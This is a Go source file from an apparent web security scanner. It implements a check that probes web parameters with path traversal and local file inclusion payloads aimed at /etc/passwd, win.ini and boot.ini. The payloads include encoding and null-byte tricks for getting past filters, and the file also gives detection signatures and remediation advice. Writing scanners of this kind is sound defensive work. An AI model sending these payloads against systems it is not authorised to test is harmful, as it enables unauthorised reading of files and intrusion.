// tachyon/internal/checks/traversal.go
//
// T-001 — Path Traversal / Local File Inclusion.
//
// Strategy: for every attack parameter and every path-like query value
// already present on the endpoint, substitute traversal payloads aimed
// at canary files on Linux (/etc/passwd, /etc/hosts) and Windows
// (C:\Windows\win.ini, C:\boot.ini). Detection looks for file-format
// signatures in the response — NOT just the payload bouncing back, which
// would be reflection, not file read.
//
// Signature rationale:
//   - "root:x:0:0:" is the invariant first field of /etc/passwd's root row
//   - "[fonts]" / "[extensions]" are section headers in win.ini
//   - "[boot loader]" is the canonical header in boot.ini
// All are case-sensitive enough to avoid false positives against generic
// text pages, and none appear in typical HTML/JSON/JS output.
//
// Encoding variants cover the main bypass layers:
//   - Plain ../
//   - URL-encoded %2e%2e%2f
//   - Double-URL-encoded %252e%252e%252f
//   - Backslash variants for Windows targets
//   - 16-bit Unicode overlong (%c0%ae) for broken decoders
//   - Null-byte (%00) suffix truncation (still works on some legacy stacks)

package checks

import (
	"context"
	"fmt"
	"net/url"
	"strings"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/types"
)

type Traversal struct{}

func NewTraversal() *Traversal { return &Traversal{} }

func (t *Traversal) ID() string   { return "T-001" }
func (t *Traversal) Name() string { return "Path Traversal / LFI" }
func (t *Traversal) Description() string {
	return "Probes parameters for path traversal and local file inclusion"
}

// payloadCanary couples a traversal string with the file-content signature
// we expect to see in the response body if the read succeeded.
type payloadCanary struct {
	payload string
	canary  string
	os      string
}

func buildTraversalPayloads() []payloadCanary {
	out := make([]payloadCanary, 0, 48)

	// Depth of 6 handles most realistic server layouts (webroot tucked
	// 1–5 directories deep). Going much deeper increases false-positive
	// pressure without adding real coverage.
	depths := []int{3, 5, 7}

	// --- Unix /etc/passwd family ---
	for _, d := range depths {
		dot := strings.Repeat("../", d)
		pctDot := strings.Repeat("%2e%2e%2f", d)
		pctDotDouble := strings.Repeat("%252e%252e%252f", d)
		unicodeDot := strings.Repeat("..%c0%af", d)

		for _, prefix := range []string{dot, pctDot, pctDotDouble, unicodeDot} {
			out = append(out, payloadCanary{
				payload: prefix + "etc/passwd",
				canary:  "root:x:0:0:",
				os:      "unix",
			})
			// Null-byte truncation for legacy PHP/Perl stacks.
			out = append(out, payloadCanary{
				payload: prefix + "etc/passwd%00",
				canary:  "root:x:0:0:",
				os:      "unix",
			})
		}
	}
	// Absolute path — webroot-unaware readers.
	out = append(out, payloadCanary{
		payload: "/etc/passwd",
		canary:  "root:x:0:0:",
		os:      "unix",
	})
	// file:// scheme (LFI via URL wrapper)
	out = append(out, payloadCanary{
		payload: "file:///etc/passwd",
		canary:  "root:x:0:0:",
		os:      "unix",
	})

	// --- Windows win.ini family ---
	for _, d := range depths {
		dot := strings.Repeat("..\\", d)
		pctDot := strings.Repeat("%2e%2e%5c", d)
		mixed := strings.Repeat("..\\", d)

		for _, prefix := range []string{dot, pctDot, mixed} {
			out = append(out, payloadCanary{
				payload: prefix + "Windows\\win.ini",
				canary:  "[fonts]",
				os:      "windows",
			})
			out = append(out, payloadCanary{
				payload: prefix + "boot.ini",
				canary:  "[boot loader]",
				os:      "windows",
			})
		}
	}
	out = append(out, payloadCanary{
		payload: "C:\\Windows\\win.ini",
		canary:  "[fonts]",
		os:      "windows",
	})

	return out
}

var traversalPayloads = buildTraversalPayloads()

// paramSuggestsPath returns true for parameter names commonly used for
// file paths. We still try every attack param, but these get tried first
// to shorten time-to-detect on obvious surfaces.
func paramSuggestsPath(name string) bool {
	lower := strings.ToLower(name)
	for _, hint := range []string{
		"file", "path", "page", "doc", "folder", "include",
		"template", "view", "dir", "download", "read", "load",
		"src", "name", "img", "image", "style", "pdf",
	} {
		if strings.Contains(lower, hint) {
			return true
		}
	}
	return false
}

func (t *Traversal) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	base, err := url.Parse(ep.URL)
	if err != nil {
		return nil, nil, nil
	}
	all := ExtractParams(base)

	// Reorder: path-hint params first.
	params := make([]Param, 0, len(all))
	var trailing []Param
	for _, p := range all {
		if paramSuggestsPath(p.Name) {
			params = append(params, p)
		} else {
			trailing = append(trailing, p)
		}
	}
	params = append(params, trailing...)

	// Baseline for differential (not used for primary signal, but we
	// record response size so we can note unusual-size hits.)
	baseRsp, _ := client.Get(ctx, ep.URL)

	for _, p := range params {
		for _, pc := range traversalPayloads {
			if ctx.Err() != nil {
				return nil, nil, nil
			}

			u := *base
			q := u.Query()
			q.Set(p.Name, pc.payload)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()

			rsp, err := client.Get(ctx, u.String())
			if err != nil || rsp == nil {
				continue
			}
			body := string(rsp.Body)
			if !strings.Contains(body, pc.canary) {
				continue
			}

			// Confirm: the canary must NOT also be in the baseline
			// (some apps legitimately echo /etc/passwd-looking content).
			if baseRsp != nil && strings.Contains(string(baseRsp.Body), pc.canary) {
				continue
			}

			return []types.Finding{t.buildFinding(ep.URL, u.String(), p.Name, pc, rsp, body)}, nil, nil
		}
	}
	return nil, nil, nil
}

func (t *Traversal) buildFinding(
	epURL, injURL, param string,
	pc payloadCanary,
	rsp *httpx.Response,
	body string,
) types.Finding {
	// Extract a small context window around the canary for evidence.
	idx := strings.Index(body, pc.canary)
	start := idx - 40
	if start < 0 {
		start = 0
	}
	end := idx + len(pc.canary) + 120
	if end > len(body) {
		end = len(body)
	}
	snippet := body[start:end]

	sev := "HIGH"
	// Reading /etc/passwd from a web server is effectively critical
	// because of information disclosure (usernames, homedirs) that
	// feeds later attacks. Flag accordingly.
	if strings.Contains(pc.canary, "root:x:0:0:") {
		sev = "CRITICAL"
	}

	return types.Finding{
		VulnerabilityID: "T-001",
		Severity:        sev,
		Description:     fmt.Sprintf("Path traversal / LFI at %s (param=%s, os=%s)", epURL, param, pc.os),
		Remediation:     "Reject user input containing path separators; canonicalise and confine reads to an allow-listed directory with realpath() + prefix check.",
		Request:         types.ScanRequest{URL: injURL, Method: "GET"},
		Verification: types.Verification{
			Status:     "verified",
			Confidence: 0.95,
			Method:     "file-signature-match",
		},
		Evidence: []types.Evidence{{
			Step:       "trigger",
			Title:      "Traversal payload",
			URL:        injURL,
			StatusCode: rsp.StatusCode,
			Snippet:    snippet,
			Notes:      fmt.Sprintf("param=%s payload=%q canary=%q", param, pc.payload, pc.canary),
		}},
	}
}
